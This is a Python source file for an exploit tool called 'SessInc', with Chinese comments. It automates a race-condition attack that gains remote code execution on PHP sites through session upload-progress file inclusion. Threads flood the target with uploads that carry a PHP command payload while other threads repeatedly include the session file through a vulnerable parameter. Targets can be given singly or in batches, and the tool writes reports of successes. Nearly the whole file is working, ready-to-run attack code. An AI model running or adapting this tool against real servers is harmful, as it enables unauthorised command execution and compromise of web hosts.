import argparse
import threading
import tomllib
from copy import copy
from datetime import datetime
from importlib.metadata import PackageNotFoundError, version
from pathlib import Path
from typing import Iterator

import exploit_utils as exp
from exploit_utils.http import URL, ContentType, UploadFile
from requests import Timeout

import sessinc.reporter as reporter
from sessinc.config import SessincConfig, config, set_config

try:
    __version__ = version("sessinc")
except PackageNotFoundError:
    __version__ = "unkown"

banner = rf"""
               _
  ______ _____(_)_ _  __  v{__version__}
 (_-< -_|_-<_-< | ' \/ _|
 /__|___/__/__/_|_||_\__|
"""

http = exp.http.get_session(pool_size=25)
log = exp.log.get_logger()


def get_args() -> argparse.Namespace:
    """获取命令行参数"""
    # TODO: 导入 config
    parser = exp.args.Parser()
    parser.add_argument(
        "--version",
        "-v",
        help="show program's version number and exit",
        action="version",
        version=f"SessInc v{__version__}",
    )
    parser.load_args(
        [
            exp.args.URL,
            exp.args.FILE,
            exp.args.OUTPUT,
            exp.args.DEBUG,
        ]
    )
    parser.add_argument("--no-previsit", help="no pre visit", action="store_true")
    parser.add_argument("--no-report", help="no report", action="store_true")
    return parser.parse_args()


def previsit(target: str) -> bool:
    """进行预先访问, 当发现目标大概率无法利用时, 返回 `False`"""
    log.debug(f"{target} - 正在进行预访问")
    try:
        http.get(url=target).raise_for_status()
        return True
    except Timeout:
        log.warn("timeout")
        return False
    except Exception as e:
        log.error(f"error: {e}")
        return False


def upload(
    target: str,
    event: threading.Event,
    file: UploadFile,
    keyword: str,
):
    """文件上传线程"""
    payload = f"<?php echo '{keyword}';{config.session.command} ?>"

    while event.is_set():
        try:
            http.post(
                url=target,
                data={"PHP_SESSION_UPLOAD_PROGRESS": payload},
                files={"file": file.to_tuple()},
            )
        except Timeout:
            log.warn("timeout")
            event.clear()
            reporter.timeout.add(target)
        except Exception as e:
            log.error(f"error: {e}")
            event.clear()
            reporter.error.add(target)


def include(
    target: str,
    event: threading.Event,
    keyword: str,
    request_config: SessincConfig.Request,
):
    """文件包含线程"""
    while event.is_set():
        try:
            resp = http.request(
                method=request_config.method,
                url=target,
                params=request_config.params,
                headers=request_config.headers,
                cookies=request_config.cookies,
                data=request_config.data,
            )
            if keyword in resp.text and event.is_set():
                event.clear()
                log.ok("session 文件包含成功")
                log.info(f"返回内容:\n{resp.text}")
                reporter.success.add(target)
        except Timeout:
            log.warn("timeout")
            event.clear()
            reporter.timeout.add(target)
        except Exception as e:
            log.error(f"error: {e}")
            event.clear()
            reporter.error.add(target)


def attack(target: URL, no_previsit: bool):
    sessid = exp.rand.rand_word(26)
    http.cookies.set("PHPSESSID", sessid)

    if not no_previsit and not previsit(target.url):
        return

    include_path = (Path(config.session.save_path) / f"sess_{sessid}").as_posix()
    vuln_arg = config.vuln.arg
    request_config = copy(config.request)

    match config.vuln.field:
        case "params":
            request_config.params[vuln_arg] = include_path
        case "headers":
            request_config.headers[vuln_arg] = include_path
        case "cookies":
            request_config.cookies[vuln_arg] = include_path
        case "data":
            request_config.data[vuln_arg] = include_path

    event = threading.Event()
    keyword = exp.rand.rand_word(12)
    upload_file = UploadFile(
        name="1.txt",
        content=b"a" * 1024 * config.upload.size,
        type=ContentType.plain,
    )

    # 创建文件包含线程
    include_threads = exp.mt.create_threads(
        include,
        kwargs={
            "target": target.url,
            "event": event,
            "keyword": keyword,
            "request_config": request_config,
        },
        n=config.include.threads,
    )
    # 创建文件上传线程
    upload_threads = exp.mt.create_threads(
        upload,
        kwargs={
            "target": target.root.url,
            "event": event,
            "file": upload_file,
            "keyword": keyword,
        },
        n=config.upload.threads,
    )
    # 启动线程并等待结束
    (include_threads + upload_threads).run().join()


def main() -> None:
    args = get_args()
    exp.misc.show_banner(banner)

    if not args.config:
        log.error("需要指定配置文件位置")
        return

    with open(args.config, "rb") as file:
        set_config(tomllib.load(file))

    if not args.no_report:
        report_path: Path = Path(
            f"report_{datetime.now().strftime('%y-%m-%d_%H-%M-%S')}"
        )
        report_path.mkdir()
        reporter.set_save_path(report_path)
        log.info(f"report will save at: {report_path}")
    else:
        reporter.close_all()

    exp.http.no_warn()

    if args.file:
        urls: Iterator[URL] = exp.fs.parse_lines_iter(args.file, parser=URL)
        for url in urls:
            attack(url, args.no_previsit)
    elif args.url:
        attack(URL(args.url), args.no_previsit)
    else:
        log.error("please enter target by `--url` or `--file`")
